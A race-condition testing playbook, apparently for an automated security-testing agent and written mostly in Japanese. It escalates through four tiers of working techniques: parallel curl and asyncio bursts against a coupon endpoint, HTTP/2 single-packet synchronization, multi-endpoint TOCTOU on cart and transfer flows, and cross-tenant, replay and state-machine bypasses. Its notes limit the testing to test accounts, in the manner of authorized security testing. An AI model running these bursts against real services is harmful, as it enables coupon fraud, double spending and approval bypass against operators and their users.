---
type: race_condition
max_iterations: 4
---

# Race Condition Refinement Strategy

## Tier 1: Naive Parallel Burst

```
N=20 parallel requests via asyncio.gather / xargs -P 20

# bash
for i in {1..20}; do
  curl -X POST https://target/redeem -H "Authorization: Bearer $T" \
    -d '{"coupon":"WELCOME10"}' &
done; wait

# Python
async def fire():
    async with httpx.AsyncClient() as c:
        await asyncio.gather(*(c.post(URL, json=BODY) for _ in range(20)))
```

**成功条件**: oracle signal-a (parallel_success > 1) AND signal-b (state delta)。
**次 tier トリガー**: success_count == 1 (idempotency 効いている可能性)。

## Tier 2: HTTP/2 Single-packet (Last-byte synchronization)

```
# Burp Turbo Intruder の "single-packet" mode 相当
# - 各 request の HEADERS+DATA frame を 1 packet にまとめて送信
# - サーバーが同時に処理開始する確率が大幅向上

# Python (httpx + h2 manual)
async with httpx.AsyncClient(http2=True) as c:
    # warm up connection
    await c.get(BASE)
    # then burst
    await asyncio.gather(*(c.post(URL, json=BODY) for _ in range(30)))

# Or use turbo-intruder.py / nuclei race templates
```

**成功条件**: HTTP/2 で 1 packet burst → oracle confirmed。
**次 tier トリガー**: HTTP/2 でも success_count == 1。

## Tier 3: Multi-endpoint TOCTOU

```
# pre-check と実行が分離している場合
1) POST /cart/check  → "valid"  (pre-check)
2) POST /cart/redeem → "applied" (実際の state change)

# 両者を別 connection で並列に投げる
# A: 20× /cart/check
# B: 直後に 20× /cart/redeem (in flight 中に)

# Multi-step workflow race
1) POST /transfer/init     amount=100
2) POST /transfer/confirm  txid=X
→ confirm を 20× 並列で叩く

# Read-after-write race
1) PUT /profile/email      newemail=...
2) GET /profile            (同時に読む)
3) 検証メール送信先が新旧どちらに飛ぶか
```

**成功条件**: 異なる endpoint の組み合わせで state inconsistency。
**次 tier トリガー**: workflow が原子的。

## Tier 4: Per-User vs Cross-User / Sub-second / Replay

```
# 異なるユーザでの同時実行 (cross-tenant)
- A 人が token を redeem 中に B 人も同じ token を redeem
- limit が global ではなく per-user なら別 issue

# Sub-second timing
- 1ms 以内のバースト (gist: socket raw write)
- Connection: Upgrade で WebSocket に乗り換えて message レベル race

# Replay against retry endpoints
- idempotency-key を sed で 1bit 変えて 20 回送る
- legitimate retry と区別困難な race

# State machine bypass
- 状態遷移の中間状態 (e.g. "pending" → "approved") に対して
  "approve" を 20× 並列 → status = approved になっていない pending を approved にできるか
```

**成功条件**: cross-tenant or state machine で violation。
**尽きたら**: refuted_with_all_tiers (atomic transaction enforced)。

## Tier Priority Rules

- **idempotency_token_enforced (r1)** → Tier 3 (multi-endpoint) — 単一 endpoint の保護は強固
- **locking_mechanism_visible (r2)** → Tier 2 (HTTP/2 の更精密な timing) or refute
- **rate_limited (r3)** → Tier 4 (sub-second window で 429 前に滑り込む)
- **partial_success_undermined (i1)** → Tier 2 (HTTP/2)
- **different_endpoint_chain (i2)** → Tier 3
- **time_of_check_separated (i3)** → Tier 3 (pre-check + execute 別並列)

## メモ

- **state reset**: tier 間で必ず target 状態を初期化 (DB 直 or 管理 UI で revert)
- 1 回の test だけでは flaky → 3 回の独立実行で 2/3 以上 success が必要
- 観測: HTTP status だけでなく state を読む API (`/api/me`, `/api/balance`) の前後 diff
- スコープ確認: race 試行は production の他ユーザに影響を与えうる → test account のみで実施
- 経済的影響を伴う race (refund / discount) はとくに低 N (5 or 10) から段階的に
